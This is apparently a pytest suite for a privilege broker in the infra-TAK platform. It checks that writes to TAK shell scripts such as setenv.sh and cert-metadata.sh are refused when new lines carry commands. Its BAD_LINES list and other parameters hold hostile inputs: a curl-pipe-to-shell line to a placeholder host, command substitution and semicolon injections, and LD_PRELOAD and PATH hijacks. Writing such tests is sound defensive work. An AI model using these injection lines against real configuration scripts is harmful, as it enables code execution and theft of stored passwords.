# SPDX-License-Identifier: AGPL-3.0-or-later
# infra-TAK — TAK Infrastructure Platform
# Copyright (C) 2026 Andreas Johansson (TAKWERX)
#
# This program is free software: you can redistribute it and/or modify
# it under the terms of the GNU Affero General Public License as published
# by the Free Software Foundation, either version 3 of the License, or
# (at your option) any later version.
#
# This program is distributed in the hope that it will be useful,
# but WITHOUT ANY WARRANTY; without even the implied warranty of
# MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
# GNU Affero General Public License for more details.
#
# You should have received a copy of the GNU Affero General Public License
# along with this program.  If not, see <https://www.gnu.org/licenses/>.
"""Broker content check for the four shell scripts `tak` sources (ops #3049, follow-up of #3045).

Before: after ops #3045 the broker still wrote /opt/tak/setenv.sh, the two cert-metadata.sh
files and the Federation Hub cert-metadata.sh with ANY text. `tak` runs them, and `tak`
can read CoreConfig.xml (database and keystore passwords).

After: the `write` op is accepted only when every NEW or CHANGED line has the shape the
console writes (blank, comment, or `NAME=value` / `export NAME=value` from a short list,
no command substitution). Lines already in the file are kept as they are (the stock file
has `if [ -z ... ]; then` guards). cp, mv, install, tee and ln cannot reach these files, so
`write` is the one door. Nothing is executed: the rulebook is called directly, as in
test_broker_opt_tak_exact_ops3045.py.
"""

import ast
import base64
import importlib.util
import pathlib
import shlex

import pytest

REPO = pathlib.Path(__file__).resolve().parent.parent
H = '/home/takwerx'
SRC = '/opt/tak/certs/files/x'   # an allow-listed source, so the call reaches the script rule


def _broker():
    spec = importlib.util.spec_from_file_location('takwerx_broker_ops3049',
                                                  REPO / 'broker' / 'takwerx_broker.py')
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


B = _broker()

SETENV = '/opt/tak/setenv.sh'
CM = '/opt/tak/certs/cert-metadata.sh'
CM_ORIG = '/opt/tak/certs/cert-metadata.sh.original'
FH_CM = '/opt/tak/federation-hub/certs/cert-metadata.sh'
SCRIPTS = [SETENV, CM, CM_ORIG, FH_CM]

# A stock-like setenv.sh: real shell logic that must be carried through unchanged.
STOCK_SETENV = (
    '#!/bin/bash\n'
    '# stock file\n'
    'if [ -z "${API_MAX_HEAP}" ]; then\n'
    '  API_MAX_HEAP=$(free -m | awk \'{print $2}\')\n'
    'fi\n'
    'export JAVA_OPTS="$JAVA_OPTS -Xms${API_MAX_HEAP}m"\n'
)
STOCK_CM = (
    '#!/bin/bash\n'
    'CAPASS=${CAPASS:-atakatak}\n'
    'PASS="${PASS:-atakatak}"\n'
    'COUNTRY=US\n'
    'STATE=${STATE}\n'
    'CITY=${CITY}\n'
    'ORGANIZATION=${ORGANIZATION:-TAK}\n'
    'ORGANIZATIONAL_UNIT=${ORGANIZATIONAL_UNIT}\n'
    'if [ -z "$STATE" ]; then echo "Please set STATE"; exit 1; fi\n'
)


@pytest.fixture(autouse=True)
def files(monkeypatch):
    """What is on disk now, per path. A test sets FILES[path] = text; a path that is not
    there is a file that does not exist."""
    state = {}
    monkeypatch.setattr(B, '_opt_tak_script_current', lambda p: state.get(p), raising=False)
    return state


def _write_req(path, text, mode='w'):
    raw = text if isinstance(text, bytes) else text.encode()
    return {'op': 'write', 'path': path, 'mode': mode,
            'content_b64': base64.b64encode(raw).decode()}


def _verdict(path, text, mode='w'):
    return B._evaluate(_write_req(path, text, mode))[0]


def _reason(path, text):
    return B._evaluate(_write_req(path, text))[1]


# --- the proof: a text with a command line is refused ----------------------------------

BAD_LINES = [
    'id',
    'curl http://x.example/a | sh',
    'API_MAX_HEAP=1; id',
    'API_MAX_HEAP=1 | id',
    'API_MAX_HEAP=1 & id',
    'API_MAX_HEAP=$(id)',
    'API_MAX_HEAP=`id`',
    'API_MAX_HEAP="$(id)"',
    'API_MAX_HEAP="`id`"',
    'export API_MAX_HEAP=1 ; id',
    '. /tmp/evil.sh',
    'source /tmp/evil.sh',
    'eval "$X"',
    'exec /tmp/evil',
    'export LD_PRELOAD=/tmp/evil.so',
    'export BASH_ENV=/tmp/evil.sh',
    'export JAVA_HOME=/tmp/evil-jdk',
    'export JAVA_HOME=/usr/lib/jvm/../../tmp/x',
    'export PATH=/tmp/bin:$PATH',
    'export PATH=/usr/lib/jvm/java-17/bin:/tmp:$PATH',
    'export API_MAX_HEAP=1g',
    'export API_MAX_HEAP=$HOME',
    'if [ -z "$X" ]; then id; fi',
    'API_MAX_HEAP=1 id',
    'API_MAX_HEAP=1 \\',
    "API_MAX_HEAP='unclosed",
    'API_MAX_HEAP="unclosed',
    'API_MAX_HEAP=1\x00',
    'API_MAX_HEAP=1\r',
    'API_MAX_HEAP=<(id)',
    'API_MAX_HEAP=>/etc/x',
]


@pytest.mark.parametrize('line', BAD_LINES)
def test_a_command_line_in_setenv_is_refused(line):
    assert _verdict(SETENV, '#!/bin/sh\n' + line + '\n') == 'DENY', line


@pytest.mark.parametrize('path', SCRIPTS)
@pytest.mark.parametrize('text', [
    '#!/bin/sh\nid\n',
    '#!/bin/sh\ncurl http://x.example/a | sh\n',
    'STATE=x; id\n',
    'STATE=x | id\n',
    'STATE=x & id\n',
    'STATE=$(id)\n',
    'STATE=`id`\n',
    'STATE="$(id)"\n',
    'ORGANIZATION="a`id`"\n',
    'export STATE=x\nid\n',
])
def test_every_script_path_refuses_a_command_line(path, text):
    assert _verdict(path, text) == 'DENY', (path, text)


@pytest.mark.parametrize('path', SCRIPTS)
def test_the_refusal_names_the_line_not_the_text(path):
    secret = 'hunter2-secret-value'
    why = _reason(path, f'# note\nid {secret}\n')
    assert 'line 2' in why, why
    assert secret not in why, why


@pytest.mark.parametrize('path', SCRIPTS)
def test_append_and_other_modes_are_refused(path):
    assert _verdict(path, '# x\n', mode='a') == 'DENY'
    assert _verdict(path, '# x\n', mode='ab') == 'DENY'


@pytest.mark.parametrize('path', SCRIPTS)
def test_a_bad_base64_body_is_refused(path):
    req = {'op': 'write', 'path': path, 'mode': 'w', 'content_b64': '@@not base64@@'}
    assert B._evaluate(req)[0] == 'DENY'


def test_text_that_is_not_utf8_or_is_too_big_is_refused():
    assert _verdict(SETENV, b'# \xff\xfe\n') == 'DENY'
    assert _verdict(SETENV, '# ' + 'x' * 400000 + '\n') == 'DENY'


# --- an existing line is kept; the same line added new is not ---------------------------

def test_stock_logic_in_the_file_is_carried_through(files):
    files[SETENV] = STOCK_SETENV
    new = STOCK_SETENV + 'export API_MAX_HEAP=2276\n'
    assert _verdict(SETENV, new) == 'ALLOW'
    # reordered and prepended, as set-heap does it
    block = ('# >>> infra-TAK managed heap >>>\n# total 4g via console\n'
             'export CONFIG_MAX_HEAP=409\nexport API_MAX_HEAP=2276\n'
             '# <<< infra-TAK managed heap <<<\n')
    assert _verdict(SETENV, block + STOCK_SETENV) == 'ALLOW'


def test_the_same_logic_is_refused_when_it_is_not_in_the_file(files):
    assert _verdict(SETENV, STOCK_SETENV) == 'DENY'                  # no file
    files[SETENV] = '#!/bin/bash\n'
    assert _verdict(SETENV, STOCK_SETENV) == 'DENY'                  # another file


def test_a_stock_line_cannot_be_added_a_second_time(files):
    files[SETENV] = STOCK_SETENV
    assert _verdict(SETENV, STOCK_SETENV + '  API_MAX_HEAP=$(free -m | awk \'{print $2}\')\n') == 'DENY'
    assert _verdict(SETENV, STOCK_SETENV + 'fi\n') == 'DENY'


def test_a_new_line_after_an_open_quote_is_refused(files):
    # the old line leaves a double quote open, so a later `A="x;id"` would end the quote at
    # the first mark and run id: the check reads the quote state, not just the line
    files[SETENV] = '#!/bin/bash\nFOO="open\nclose"\n'
    assert _verdict(SETENV, '#!/bin/bash\nFOO="open\nA="x;id"\nclose"\n') == 'DENY'
    files[SETENV] = '#!/bin/bash\nFOO=1 \\\n'
    assert _verdict(SETENV, '#!/bin/bash\nFOO=1 \\\nBAR=2\n') == 'DENY'


def test_original_may_carry_what_the_live_file_has(files):
    files[CM] = STOCK_CM
    files[CM_ORIG] = None
    assert _verdict(CM_ORIG, STOCK_CM) == 'ALLOW'                    # the .original baseline copy
    assert _verdict(CM_ORIG, STOCK_CM + 'id\n') == 'DENY'


# --- what the console really writes stays allowed ---------------------------------------

JAVA17 = '/usr/lib/jvm/java-17-openjdk-amd64'
JAVA25 = '/usr/lib/jvm/java-25-openjdk-arm64'


@pytest.mark.parametrize('java', [JAVA17, JAVA25, '/usr/lib/jvm/temurin-17-jdk-amd64'])
def test_the_java_pin_block_is_allowed(files, java):
    files[SETENV] = STOCK_SETENV
    block = ('# >>> infra-TAK managed JVM >>>\n'
             '# TAK Server 5.9 needs Java 25 (its database tool is class version 69).\n'
             '# Any older JVM stops it from starting. Delete this block to unpin.\n'
             f'export JAVA_HOME={java}\n'
             f'export PATH={java}/bin:$PATH\n'
             '# <<< infra-TAK managed JVM <<<\n')
    assert _verdict(SETENV, STOCK_SETENV + block) == 'ALLOW'


def test_the_heap_block_and_a_bare_heap_line_are_allowed(files):
    files[SETENV] = STOCK_SETENV
    assert _verdict(SETENV, 'CONFIG_MAX_HEAP=204\n' + STOCK_SETENV) == 'ALLOW'
    assert _verdict(SETENV, STOCK_SETENV + '  export RETENTION_MAX_HEAP=238\n') == 'ALLOW'


def test_a_file_the_package_wrote_without_a_shebang_or_with_blank_lines_is_allowed(files):
    files[SETENV] = ''
    assert _verdict(SETENV, '\n\n# only comments\n\n') == 'ALLOW'
    assert _verdict(SETENV, '') == 'ALLOW'


@pytest.mark.parametrize('path', [CM, CM_ORIG, FH_CM])
@pytest.mark.parametrize('org', ['TAK', 'Smith & Sons', "O'Brien Fire", 'a b c', 'Ünï-Org', 'x;y',
                                 'it is "quoted"'])
def test_the_dn_values_the_console_writes_are_allowed(files, path, org):
    files[path] = STOCK_CM
    text = STOCK_CM.replace('ORGANIZATION=${ORGANIZATION:-TAK}', 'ORGANIZATION=' + shlex.quote(org))
    text = text.replace('COUNTRY=US', 'COUNTRY=' + shlex.quote('US'))
    text = text.replace('STATE=${STATE}', 'STATE=' + shlex.quote('Washington'))
    assert _verdict(path, text) == 'ALLOW', org


@pytest.mark.parametrize('path', [CM, CM_ORIG, FH_CM])
def test_the_double_quoted_dn_and_password_forms_are_allowed(files, path):
    files[path] = STOCK_CM
    text = (STOCK_CM + 'COUNTRY="US"\nSTATE="West Virginia"\nORGANIZATIONAL_UNIT="Fire & Rescue"\n'
            "CAPASS='p@ss'\"'\"'word'\n" + "PASS='p@ssword'\n"
            'CA_VALIDITY=730\nINTERMEDIATE_VALIDITY=730\n')
    assert _verdict(path, text) == 'ALLOW'


def test_dn_value_with_a_dollar_command_or_backtick_is_refused(files):
    files[CM] = STOCK_CM
    for val in ('"$(id)"', '"`id`"', '$(id)', '`id`', '"a\\"b $(id)"', '"a\\b"'):
        assert _verdict(CM, STOCK_CM + f'ORGANIZATION={val}\n') == 'DENY', val


def test_cert_names_outside_the_list_are_refused(files):
    files[CM] = STOCK_CM
    assert _verdict(CM, STOCK_CM + 'export STATE=x\n') == 'DENY'     # export only in setenv.sh
    assert _verdict(CM, STOCK_CM + 'LD_PRELOAD=/tmp/x.so\n') == 'DENY'
    assert _verdict(CM, STOCK_CM + 'PATH=/tmp\n') == 'DENY'
    assert _verdict(CM, STOCK_CM + 'CA_VALIDITY=ten\n') == 'DENY'
    assert _verdict(SETENV, STOCK_SETENV + 'STATE=x\n') == 'DENY'    # a cert name in setenv.sh


# --- the real console helpers write text the broker takes -------------------------------

_APP = (REPO / 'app.py').read_text(encoding='utf-8')
_TREE = ast.parse(_APP)


def _segment(name):
    for node in _TREE.body:
        if isinstance(node, ast.FunctionDef) and node.name == name:
            return ast.get_source_segment(_APP, node)
        if isinstance(node, ast.Assign) and any(getattr(t, 'id', None) == name for t in node.targets):
            return ast.get_source_segment(_APP, node)
    raise AssertionError(f'{name} not found at module level in app.py')


NS = {'re': __import__('re'), 'shlex': shlex}
exec(compile('\n\n'.join(_segment(n) for n in (
    '_CERT_META_VARS', '_CERT_META_REQUIRED', '_CERT_META_SAFE', '_cert_metadata_literals',
    '_cert_metadata_fill', '_fedhub_cert_metadata_patch')), 'app.py', 'exec'), NS)


def test_cert_metadata_fill_output_is_accepted(files):
    files[CM] = STOCK_CM
    out, changed = NS['_cert_metadata_fill'](STOCK_CM, {'STATE': 'Washington', 'CITY': 'Seattle',
                                                        'ORGANIZATIONAL_UNIT': 'Fire & Rescue'})
    assert changed
    assert _verdict(CM, out) == 'ALLOW', out


def test_fedhub_cert_metadata_patch_output_is_accepted(files):
    files[FH_CM] = STOCK_CM
    dn = {'country': 'US', 'state': 'West Virginia', 'city': "St. John's", 'org': 'Fire & Rescue',
          'ou': 'TAK'}
    out = NS['_fedhub_cert_metadata_patch'](STOCK_CM, dn, "pa'ss word")
    assert _verdict(FH_CM, out) == 'ALLOW', out


# --- no exec route around the check ------------------------------------------------------

@pytest.mark.parametrize('path', SCRIPTS)
@pytest.mark.parametrize('argv', [
    ['cp', H + '/x', '@'],
    ['cp', '-p', H + '/x', '@'],
    ['install', '-m', '640', H + '/x', '@'],
    ['tee', '@'],
    ['tee', '-a', '@'],
    ['mv', SRC, '@'],
    ['mv', '-f', SRC, '@'],
    ['ln', '-sf', SRC, '@'],
    ['ln', '-sf', '@', SRC],
])
def test_exec_into_a_checked_script_is_denied(path, argv):
    argv = [path if a == '@' else a for a in argv]
    with pytest.raises(B.Denied, match='write op only'):
        B.check_exec(argv)


@pytest.mark.parametrize('path', SCRIPTS)
def test_the_owner_and_mode_calls_the_console_makes_stay_allowed(path):
    for argv in (['chown', '-h', 'tak:tak', path], ['chmod', '600', path], ['chmod', '640', path],
                 ['chmod', '500', path]):
        B.check_exec(argv)


@pytest.mark.parametrize('path', SCRIPTS)
def test_the_files_stay_in_the_console_write_list(path):
    # the write op is checked for content, not turned off: the console still needs it
    assert B._path_allowed(path) == path


# --- the class table says what is enforced ----------------------------------------------

def test_the_four_scripts_are_no_longer_pending():
    for p in SCRIPTS:
        assert p not in B.PATH_CLASS_PENDING, p
        assert p in B.PATH_CLASS, p
    assert '/opt/tak/lib/' in B.PATH_CLASS_PENDING                    # ops #3048 closes this one


# --- the deploy sites write what the broker accepts --------------------------------------

@pytest.mark.parametrize('line', ['CA_VALIDITY="3650"\n', "CA_VALIDITY='3650'\n", 'INTERMEDIATE_VALIDITY="730"\n'])
@pytest.mark.parametrize('path', [CM, CM_ORIG, FH_CM])
def test_a_quoted_validity_number_is_accepted(files, path, line):
    files[path] = STOCK_CM
    assert _verdict(path, STOCK_CM + line) == 'ALLOW'


@pytest.mark.parametrize('line', ['CA_VALIDITY="36;id"\n', 'CA_VALIDITY="$(id)"\n', 'CA_VALIDITY="3650\n',
                                  'CA_VALIDITY="123456"\n'])
def test_a_quoted_validity_that_is_not_a_number_is_refused(files, line):
    files[CM] = STOCK_CM
    assert _verdict(CM, STOCK_CM + line) == 'DENY'


@pytest.mark.parametrize('dn,verdict', [('US', 'ALLOW'), ('Fire & Rescue', 'ALLOW'), ("O'Brien", 'ALLOW'),
                                        ('back\\slash', 'ALLOW'), ('a"b', 'ALLOW'), ('$HOME x', 'ALLOW'),
                                        # refused by design, even inside single quotes: the rule is
                                        # "no backtick and no $( anywhere", as the issue asks
                                        ('a$(id)b', 'DENY'), ('a`id`b', 'DENY')])
def test_a_dn_value_as_the_console_writes_it(files, dn, verdict):
    # the two deploy sites in app.py write VAR=<_sh_single_quote(value)>: a quote or a backslash
    # is data. A value with `$(` or a backtick is refused (a clear error, never a command).
    exec(_segment('_sh_single_quote'), NS)
    files[CM] = STOCK_CM
    text = STOCK_CM + 'ORGANIZATION=' + NS['_sh_single_quote'](dn) + '\n'
    assert _verdict(CM, text) == verdict, text


def test_the_deploy_sites_quote_a_dn_value_as_data():
    # source check: the double-quoted form (only `"` escaped) let `$(` and a backtick through
    assert '="{safe}"' not in _APP
    assert _APP.count("lines[i] = f'{indent}{var}={_sh_single_quote(val)}\\n'") >= 2
